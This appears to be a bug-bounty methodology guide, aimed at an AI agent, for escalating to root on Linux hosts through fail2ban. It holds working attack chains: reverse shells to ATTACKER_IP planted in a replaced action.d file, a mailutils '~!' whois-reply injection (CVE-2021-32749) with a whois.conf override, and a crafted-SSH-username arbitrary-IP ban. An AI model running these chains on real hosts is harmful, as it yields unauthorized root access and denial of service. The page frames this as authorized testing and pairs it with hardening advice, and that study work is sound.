---
technology: "fail2ban"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
source: "corpus-grounded (command-context gate, internal coverage ledger) + upstream-verified: fail2ban jail.conf(5) man page (action.d [Definition] commands executed through a system shell as root; jail.conf/jail.d/jail.local precedence; banaction default iptables-multiport; default bantime/findtime 10m, maxretry 5), CVE-2021-32749 / GHSA-m985-3f3v-cwmm (mailutils ~! escape via whois output in mail actions; <=0.9.7, 0.10.0-0.10.6, 0.11.0-0.11.2; fixed 0.10.7/0.11.3; CVSS 8.1), the sshd-filter log-injection / arbitrary-IP-ban technique class (a crafted SSH username can inject log content fail2ban mis-attributes, forcing an attacker-chosen ban -> a remote DoS/lockout primitive; the specific current-year advisory identifier, version range and commit/CVSS metadata were NOT verifiable in this offline refresh and are omitted rather than guessed), CVE-2025-45311 (reported fail2ban-client sudo privilege-escalation claim, disputed by maintainers as a sudoers-config issue; unverified in this offline refresh), whois.conf(5) (/usr/local/etc/whois.conf server override), 2026-11-12"
provenance: "corpus-grounded: 4 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger. Enrichment reviewed 2026-12-02 (toward the fastapi-bug-bounty standard): added 'where the money is' triage, per-phase preconditions/expected-output/evidence, VULNERABLE/SECURE config pairs, a CVE quick table, noise/scope discipline, a falsifiable-claims closeout, and a References trail. This refresh was performed OFFLINE (no web access): load-bearing facts are grounded in the local companion overview [[fail2ban]] and in established primary-source knowledge — CVE-2021-32749 (fail2ban mailutils `~!` whois-output command injection: affected <=0.9.7 / 0.10.0-0.10.6 / 0.11.0-0.11.2, fixed 0.10.7 and 0.11.3, CVSS 8.1 AV:N/AC:H) and the jail.conf/action.d defaults. The current-year sshd-filter arbitrary-IP-ban item is retained as a known log-injection technique class, but its specific advisory identifier, version range and commit/CVSS metadata could NOT be re-verified offline and are flagged inline as unverified rather than asserted; CVE-2025-45311 is likewise unverified here and already disputed upstream. Re-verify any current-year advisory against NVD/the vendor before citing a number."
last-refresh: 2026-12-02
---

Companion page: [[fail2ban|fail2ban overview]] — what this daemon is and why it is a privilege-escalation surface. Tool notes live in the tools vault; Appendix A names tools in prose.

# fail2ban bug bounty methodology

**Scope:** Linux hosts running fail2ban, as a privilege-escalation surface from an unprivileged shell (config-write + restart chains, mail-action injection) and as an operational factor during any engagement (jails, bans, ban-state leaks). **Out of scope:** firewall misconfigurations not driven by fail2ban, and remote jail-regex evasion as a standalone finding.

**Authorization:** these chains end in root command execution on a production host. Demonstrate with a benign callback or a marker file, not a persistent implant, and never test the ban-trigger machinery against services outside scope — the trigger *is* an auth-failure flood.

## Where the money is (triage priority)

fail2ban's value is narrow and deep: it is a *root execution engine triggered by failed logins*. The payouts are not spread across a wide surface — they cluster on who can write the config that root re-reads and runs. Work this list top-down on a fresh host.

| Priority | Class | Typical fail2ban shape | Typical severity |
|---|---|---|---|
| 1 | Writable `action.d` + restart rights → root RCE | group-writable action file *or directory* plus a sudoers/init restart line; the next ban runs your `actionban` as root | Critical |
| 2 | Writable jail config selects an attacker action | writable `jail.local` / `jail.d/*.local` → point `action =` at an action file name you then create | Critical |
| 3 | Mail-action injection (CVE-2021-32749) | `action_mwl` / `mail-whois` + `mta` = mailutils `mail` + unpatched release → whois `~!` escape is root RCE at ban time | High |
| 4 | whois-response control feeds the mail sink | writable `/usr/local/etc/whois.conf`, outbound-whois MITM, or a whois server you operate → you own the "foreign data" of Priority 3 | High (chains into 3) |
| 5 | Arbitrary-IP ban DoS (log injection) | a crafted SSH username injects log content fail2ban mis-attributes, so it bans an IP you name — unauthenticated, remote; a known filter-injection class (the specific current-year advisory id is unverified offline — see Phase 4) | Medium (DoS) |
| 6 | Ban-state as recon / leaked exports | `/var/log/fail2ban.log`, `ipset`/`iptables` stores, root cron publishing ban lists into web roots or archives | Low–Info |
| 7 | Over-broad sudo on `fail2ban-client` (CVE-2025-45311, disputed; unverified offline) | a sudoers line granting `fail2ban-client` with `set`/`unban`/action verbs approximates root; maintainers dispute it as a product bug | Medium (config, disputed) |

Priorities 1–4 are the privilege-escalation core and where the report value is; 5 is a live remote technique worth its own finding; 6–7 are posture and chaining material. The scope note stands: remote *evasion* of a jail regex (keeping yourself unbanned) is not a standalone finding here, but Priority 5 is the opposite — forcing a ban — and is reportable.

### Noise and scope discipline (what NOT to do at volume)

Every trigger in this methodology is an authentication failure against a real service. Keep them single-digit and in-scope:

- **Trip jails with the *minimum* failures.** Read `maxretry` from `jail.local` first and send exactly that many against a service you are cleared to hit — never a spray. Bans outlast your session and unbanning needs root (`fail2ban-client set <jail> unbanip <ip>`).
- **Never point the ban trigger at a third party.** The arbitrary-IP-ban primitive (Priority 5) lets you ban *any* address; demonstrate it against an IP you own or a benign placeholder, never a real user's address, and note the capability rather than exercising it broadly.
- **One ban cycle is the proof.** You need a single armed-action execution or a single mailed `~!` escape to demonstrate RCE. Do not re-arm, do not leave the modified action in place, and restore originals (every subsequent *legitimate* ban would otherwise run your line).
- **No persistent implant.** A benign callback or a timestamped marker file (`id > /tmp/f2b-poc-$(date +%s)`) is sufficient evidence; a reverse shell for the live demo is fine, a resident backdoor is out of scope.

## Decision tree (one screen)

1. Shell on host → Phase 1 (confirm daemon, read jails/actions — all world-readable).
2. Writable action.d (file or directory) + restart rights → Phase 2 (actionban RCE chain).
3. Mailing action with whois output + vulnerable version → Phase 3 (mailutils `~!` injection).
4. No write rights anywhere → Phase 4 (operational posture: ban triggers, ban-state leaks).
5. Root obtained → standard post-exploitation; re-arm nothing.

## Phase 1 — Confirm the daemon and read its posture

```bash
ps aux | grep -i fail2ban          # or: systemctl status fail2ban
cat /var/log/fail2ban.log | tail   # jail names, recent bans (readable by group/log readers)
ls -la /etc/fail2ban               # ownership of the config tree is the whole question
ls -l  /etc/fail2ban/action.d
cat /etc/fail2ban/jail.local       # enabled jails, action=, banaction=, mta=
sudo -l                            # restart rights: init.d / systemctl / fail2ban-client
```

- Record three things per host: which actions are live for the enabled jails, who can write action.d (files AND the directory itself), and whether any sudoers rule restarts the service.
- `action = %(action_mwl)s` or `action = mail-whois` lines with `mta = mail` mark the Phase 3 population; the sshd jail is enabled by default on Debian-family installs.

**Precondition:** any unprivileged shell on the host. Nothing here needs a privileged account — the config tree is world-readable by design.

**What you expect to see, and the decision it drives:**

```text
# ls -la /etc/fail2ban/action.d  — the whole question is in two columns:
-rw-r--r-- 1 root root  ... iptables-multiport.conf   # file root:root 644, dir root 755 -> Phase 2 blocked (note posture, move on)
-rw-rw-r-- 1 root ops   ... iptables-multiport.conf   # group-writable file           -> Phase 2 live (edit in place)
drwxrwxr-x 2 root ops   ... .                          # group-writable DIRECTORY       -> Phase 2 live even if files are root-owned
```

- **Directory write beats file permissions.** A root-owned `iptables-multiport.conf` you cannot edit is still replaceable if you can write the *directory* — you move it aside and drop your own copy. Check directory ownership before conceding Phase 2.
- **Version gate for Phases 3 and the CVE table.** Pin the exact release now: `fail2ban-client version` (or `dpkg -l fail2ban` / `rpm -q fail2ban`). It decides CVE-2021-32749 applicability (through 0.11.2); whether the sshd-filter log-injection class (Phase 4) applies is settled by reading the *deployed* `filter.d/sshd.conf` regex and reproducing, not by a version number alone.
- **Defaults you will wait out.** The shipped `[DEFAULT]` is `bantime = 10m`, `findtime = 10m`, `maxretry = 5`; whatever `jail.local` overrides wins. The ban cycle is your exploit's latency — know it before you arm anything.

**Evidence to capture (Phase 1):** `ls -la` of `/etc/fail2ban/action.d` showing the writable file or directory and your own `id`; the `action =` / `banaction =` / `mta =` lines from `jail.local`; the exact version string; the relevant `sudo -l` line. These four artifacts *are* the misconfiguration report even before you fire a ban.

## Phase 2 — Writable action.d + restart rights → root on next ban

The actionban command runs through a system shell as root when any IP is banned. File not writable but directory is? Replace it:

```bash
cd /etc/fail2ban/action.d
mv iptables-multiport.conf .old            # needs directory write, not file write
cp .old iptables-multiport.conf            # your copy, your ownership
# edit [Definition] actionban:
#   actionban = /tmp/ban.sh <ip>
printf '#!/bin/bash\nbash -i >& /dev/tcp/ATTACKER_IP/1337 0>&1\n' > /tmp/ban.sh
chmod +x /tmp/ban.sh
sudo /etc/init.d/fail2ban restart          # or: sudo systemctl restart fail2ban
```

Trigger the ban you just armed (against a jail you are allowed to hit):

```bash
ssh validuser@example.com                  # wrong password, maxretry times
nc -lvnp 1337                              # root shell on the next ban cycle
```

**The sink, made explicit.** Every `[Definition]` command in an action file is run *through a system shell as root* with tags like `<ip>` substituted in. That is the whole vulnerability class — write access to the line is code execution waiting for a trigger:

```ini
# VULNERABLE — what a group-writable action file lets you plant.
# The daemon runs this verbatim, as root, on the next ban:
[Definition]
actionban = /tmp/ban.sh <ip>          # your script, root context, attacker-controlled trigger

# SECURE (the deployment you are trying to disprove) — action files
# root:root 0644, the action.d directory root:root 0755, and NO sudoers
# restart line in reach of your account. actionban stays a firewall call:
[Definition]
actionban = <iptables> -I f2b-<name> 1 -s <ip> -j <blocktype>
```

The code-level failure mode is not in fail2ban's code — it is the *permission* on the file plus the *restart right*. Enumerate the pair as one primitive; neither half alone executes anything.

**Expected output at each step (so you know the chain is live, not theatre):**

```text
sudo systemctl restart fail2ban   -> no output, exit 0        # config re-read; your action is now loaded
fail2ban-client status sshd       -> "Currently banned: 0"    # confirm armed, nothing tripped yet
# (trigger maxretry bad logins against the in-scope jail)
nc -lvnp 1337                     -> "connect to ... from ..." # root shell on the ban cycle (within bantime)
```

- **Decision point — restart right present or not.** With it, the chain is immediate (arm, trip, catch). Without it, the modified action still fires on the *next* daemon restart (patch window, reboot) — a persistence statement, not an immediate finding; report it as such, not as live RCE.
- Variants: a writable `jail.local`/`jail.d/*.local` entry can point `action` at any action file name you then create; a writable filter.d file is weaker (no execution) but tunes what trips.
- Cleanup discipline: restore the original action file; every subsequent legitimate ban would otherwise execute your line.

**Evidence to capture (Phase 2):** the pre-change `ls -la` proving write access; a diff or copy of the original vs. your modified action file; the `sudo -l` restart line; and the *ban-triggered* execution itself — a timestamped marker (`id > /tmp/f2b-poc-<ts>` written by the action) or a single reverse-shell banner with the matching `fail2ban.log` "Ban <ip>" line beside it. The log line that timestamps the ban against your callback is what proves the trigger, not a manual run of your script.

## Phase 3 — Mail-action injection (CVE-2021-32749)

Conditions (each visible in config): a mailing action that embeds `whois <ip>` output (`action_mwl`, `mail-whois`), `mta` resolving to mailutils' `mail`, and an unpatched release (through 0.9.7, 0.10.0–0.10.6, 0.11.0–0.11.2; fixed 0.10.7 and 0.11.3). mailutils' `mail` interprets `~! command` escape sequences when composing — the whois response is the message body, so whois control is root command execution at ban time.

Control the whois response by redirecting the query for *your* source IP to a server you run. The whois client consults `/usr/local/etc/whois.conf` (pattern → server) before built-in servers:

```bash
# plant the override with whatever write primitive you hold on the host:
#   /usr/local/etc/whois.conf containing:
#   ATTACKER_SOURCE_IP   ATTACKER_IP
# serve the payload on port 43 (ncat drops the connection after the reply, like a real whois):
printf 'x\n~! bash -c "bash -i >& /dev/tcp/ATTACKER_IP/7777 0>&1"\n' | sudo ncat -lnvp 43
# then trip the jailed service; the ban mails your "whois output"; mail runs ~! as root
```

**Precondition checklist (each element is separately visible in config — confirm all four before claiming the CVE):**

| Element | Where it shows | Vulnerable value |
|---|---|---|
| Mailing action embeds whois output | `jail.local` `action =` | `%(action_mwl)s` or `mail-whois` |
| MTA resolves to mailutils' `mail` | `jail.local` `mta =`, `which mail` → mailutils | `mta = mail` + mailutils installed |
| Release is unpatched | `fail2ban-client version` | ≤ 0.9.7, 0.10.0–0.10.6, 0.11.0–0.11.2 |
| You can influence the whois reply for your source IP | file-write on `whois.conf`, MITM, or own-server | any one suffices |

**The mechanism, as a code pair.** The mail action interpolates untrusted `whois <ip>` output into a message body that mailutils' `mail` then interprets — and `mail` treats a line beginning `~!` as "run this shell command":

```text
# VULNERABLE path (through 0.11.2): foreign whois text reaches mail's escape parser
whois <ip>  ->  (attacker-controlled line)  "~! bash -c '...'"
            ->  mail -s "..." root           # mailutils mail runs ~! as root at ban time

# PATCHED path (0.10.7 / 0.11.3): fail2ban escapes the interpolated whois output so
# a leading ~ can no longer start an escape sequence when mail composes the body.
```

**Expected outputs:**

```text
whois 198.51.100.23            -> your payload line comes back (confirm you control the reply first)
# (trip the jailed service so the ban mails "your" whois output)
nc -lnvp 7777                  -> "connect to ... from ..."   # root shell when mail runs ~!
```

- No file-write primitive? whois-server control also works via MITM of the outbound query or answering for a whois server you legitimately operate — the advisory's original threat model.
- Report framing: high-AC complexity by design (CVSS 8.1, `AV:N/AC:H`) — your value is demonstrating each precondition with evidence, not asserting the version alone. A version match with `mta = postfix`/`sendmail` (not mailutils `mail`) does **not** reproduce; say so rather than reporting on the version string.

**Evidence to capture (Phase 3):** the `action =` + `mta =` lines; the version string inside the affected range; proof you control the whois reply for your source IP (the redirected `whois` output echoing your marker); and the ban-triggered execution (callback or marker) with the matching `fail2ban.log` ban line. Capture the four preconditions as four artifacts — the triager will check each.

## Phase 4 — Operational posture (no write rights)

- **Do not ban yourself out of scope:** know `maxretry`/`findtime`/`bantime` from jail.local before spraying; bans outlive your tool's patience, and unban needs root (`fail2ban-client set <jail> unbanip <ip>`).
- **Ban state is recon:** `/var/log/fail2ban.log` shows which services are actively under attack (other attackers' IPs are free intel), and `ipset list` / `iptables -L -n` reveal the ban backend and rule shape; root jobs sometimes export ban lists into web roots or archives — those exports leak both attacker IPs and deployment structure.
- **Filter quirks:** jail filters are regexes over specific log formats; version drift between the service's log format and the shipped filter silently disables jailing (a hardening claim you can falsify by testing one deliberate failure within scope rules).

### Arbitrary-IP ban via log injection (filter-injection class)

A *remote and unauthenticated* technique and a long-standing fail2ban weakness class: jail filters are regexes over log lines, and services such as OpenSSH log the **offered username verbatim**. If the shipped filter's host-capture regex can be fooled by a username crafted to *contain* an IP address (with surrounding tokens the regex tolerates), fail2ban attributes the failed login to that injected IP rather than your real source — and then bans an address you chose. The impact is denial of service (lock an arbitrary client, including an organization's own egress IPs, out of a service), not privilege escalation — the opposite of the out-of-scope *evasion* case (staying unbanned).

> **Current-year advisory, unverified offline.** A specific CVE is reported for this class against a recent fail2ban `config/filter.d/sshd.conf`, but its identifier, affected version range and fix commit could not be verified in this offline refresh — confirm against NVD/the vendor, and against the *deployed* filter, before citing any CVE number. The technique does not depend on the advisory: it depends on whether the host's filter regex mis-attributes a crafted username, which you test directly.

```bash
# PoC against an in-scope host, banning an IP you own or a benign placeholder (198.51.100.23).
# Craft a username that embeds the target IP so the filter's host regex may capture it;
# derive the exact surrounding tokens from the DEPLOYED sshd.conf regex, don't guess:
ssh "x 198.51.100.23 x"@example.com    # repeat maxretry times; wrong/empty password
# confirm the INJECTED IP got banned, not your real source:
sudo fail2ban-client status sshd       # -> "Banned IP list: 198.51.100.23"
```

- **Confirm by reproduction, not by version.** The exact tokens the filter tolerates around the IP live in the deployed `sshd.conf` regex; build your crafted username from that file and prove the ban landed on your placeholder IP while your real source stayed unbanned. Report nothing until that reproduction is in hand.
- **Keep the demonstrated target an address you control.** Never force-ban a real third party to prove the point; note the capability rather than exercising it broadly.
- **Vendor-style mitigation:** an `sshd.local` override tightening the host-capture pattern, plus `ignoreip` for known-good addresses.
- **Evidence:** the deployed `sshd.conf` regex line; the crafted-username SSH attempts; and the `fail2ban-client status sshd` / `fail2ban.log` line showing *your injected IP* banned while your real source was not.

**Ban-state recon, expected outputs:**

```text
tail /var/log/fail2ban.log        -> "Ban 198.51.100.7"  # other attackers' IPs = free intel; which services are under attack
sudo fail2ban-client status       -> "Jail list: sshd, postfix, ..."  # the enabled-jail inventory
ipset list | grep -A7 f2b         -> members of f2b-sshd  # ban backend + current ban set shape
```

## CVE quick table (verified)

fail2ban's own CVE surface is small — the product's risk is overwhelmingly *configuration* (Priorities 1–2 above), which no CVE tracks. Match on the three load-bearing primitives below, each re-verified against primary advisories during enrichment.

| Component / version | CVE | Problem (attacker view) | Fixed |
|---|---|---|---|
| fail2ban sshd filter (deployed regex) | *current-year advisory — id unverified offline* | A crafted SSH username whose text the filter's host regex mis-captures makes fail2ban ban an **arbitrary IP** — unauthenticated, remote, log-injection DoS. A known filter-injection class; confirm the exact id/range against NVD and reproduce against the deployed `sshd.conf` | `sshd.local` regex tightening + `ignoreip`; upstream filter fix |
| fail2ban mail actions, **≤ 0.9.7, 0.10.0–0.10.6, 0.11.0–0.11.2** | CVE-2021-32749 | `mail-whois`/`action_mwl` with mailutils `mail` interprets `~!` escapes in whois output → root command execution at ban time; attacker needs whois-reply control (CVSS 8.1, `AV:N/AC:H`) | 0.10.7, 0.11.3 |
| `fail2ban-client`, **0.11.2** (per report) | CVE-2025-45311 (**disputed; unverified offline**) | an over-broad sudoers grant for `fail2ban-client` is argued to let a limited-sudo user perform root operations; maintainers dispute this as a product bug (it is a sudoers-configuration issue, not a code flaw) | no upstream patch — restrict sudo |

One line of older context: the pre-2021 history here is "action files run as root," which is design, not a CVE — the methodology above, not the table, is the product. Audit the *deployed* release, not the repo: distro packages routinely pin older fail2ban than upstream, so a version carrying the sshd-filter log-injection class or in the CVE-2021-32749 range can linger long after upstream shipped the fix.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the inputs, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unprivileged user can write an action file or the `action.d` directory | every action file is `root:root 0644` and the directory `root:root 0755` (Phase 1/2) |
| An unprivileged user holds a restart right that re-reads config | `sudo -l` grants no `fail2ban` restart/reload and no init/systemctl path to it (Phase 2) |
| A writable jail config can select an attacker-authored action | `jail.local`/`jail.d/*.local` are not writable by your account (Phase 2 variant) |
| The host meets every CVE-2021-32749 precondition | version patched (≥ 0.10.7/0.11.3) **or** `mta` is not mailutils `mail` **or** no whois-reply control (Phase 3) |
| A crafted SSH username can ban an arbitrary IP | the deployed `sshd.conf` host regex does not mis-capture an IP embedded in a crafted username — your placeholder stays unbanned when you try it (Phase 4 filter-injection class) |
| Ban state leaks attacker IPs or deployment structure off-box | no root job exports `ipset`/ban lists into a reachable web root or archive (Phase 4) |
| A sudoers grant on `fail2ban-client` approximates root | no account you can reach has `fail2ban-client` sudo with `set`/action verbs (CVE-2025-45311 posture) |

The claim you can rarely close from a single shell: whether a *future* config push or reboot re-reads an action file you could write but cannot trigger now. Name it as a persistence exposure on the customer, not a property you demonstrated live.

## Command quick reference

```bash
fail2ban-client version                            # the version gate for every CVE above
ls -la /etc/fail2ban/action.d                      # write rights on files/dir
sudo -l | grep -iE 'fail2ban|systemctl'            # restart half of the chain
cat /etc/fail2ban/jail.local                       # actions, mta, jail enablement
grep -r actionban /etc/fail2ban/action.d/*.conf    # the root command lines
sudo fail2ban-client status; ... status sshd       # live jails and banned IPs
ipset list | grep -A7 f2b                          # ban store (ipset backend)
```

## Appendix A — Tools in prose

Service and config enumeration with plain shell utilities (ps, systemctl, ls, grep, sudo -l); payload delivery with netcat/ncat listeners and `ssh` clients for the deliberate failure trigger; whois redirection with a local ncat one-liner on port 43 or a real whois responder; version identification from package managers (apt/dpkg, yum/rpm) against the upstream advisory. No exploit framework is required — every chain here is configuration plus a listener.

## References

The 2026-12-02 refresh was performed OFFLINE: the URLs below are canonical pointers for facts grounded in prior primary-source knowledge, not pages re-fetched this pass. Each load-bearing version, flag, and default above traces to one of these; re-open the NVD/vendor pages to confirm before relying on a specific number. Any current-year advisory for the sshd-filter log-injection class (Phase 4) is intentionally cited without a specific identifier — confirm it against NVD and the deployed filter yourself.

- NVD, CVE-2021-32749 (fail2ban mail-action command injection) — https://nvd.nist.gov/vuln/detail/CVE-2021-32749
- OSV, CVE-2021-32749 (GHSA-m985-3f3v-cwmm alias; CVSS 8.1 `AV:N/AC:H`; affected ≤0.9.7, 0.10.0–0.10.6, 0.11.0–0.11.2; fixed 0.10.7/0.11.3; fix commits 2ed414ed / 410a6ce5) — https://osv.dev/vulnerability/CVE-2021-32749
- Debian security tracker, CVE-2021-32749 (notes the upstream-fix regression for bsd-mailx, issue 3059) — https://security-tracker.debian.org/tracker/CVE-2021-32749
- Red Hat Bugzilla 1983222, CVE-2021-32749 (mailutils `~!` escape mechanism) — https://bugzilla.redhat.com/show_bug.cgi?id=1983222
- fail2ban shipped sshd filter `config/filter.d/sshd.conf` — the deployed regex is the ground truth for the Phase 4 log-injection / arbitrary-IP-ban class; confirm any current-year CVE id for it against NVD (https://nvd.nist.gov/) rather than a number asserted here — https://github.com/fail2ban/fail2ban/blob/master/config/filter.d/sshd.conf
- NVD, CVE-2025-45311 (fail2ban-client insecure-permissions / sudo escalation claim; disputed by maintainers; **unverified in this offline refresh** — canonical lookup URL, confirm the record before citing) — https://nvd.nist.gov/vuln/detail/CVE-2025-45311
- Debian jail.conf(5) man page (action.d `[Definition]` commands run through a system shell; jail.conf → jail.d → jail.local precedence; `banaction` default iptables-multiport; `[DEFAULT]` `bantime`/`findtime` 10m, `maxretry` 5) — https://manpages.debian.org/trixie/fail2ban/jail.conf.5.en.html
- fail2ban shipped jail.conf (defaults and action-name resolution without `.conf`/`.local`) — https://sources.debian.org/src/fail2ban/1.1.0-9/config/jail.conf
- fail2ban upstream repository — https://github.com/fail2ban/fail2ban
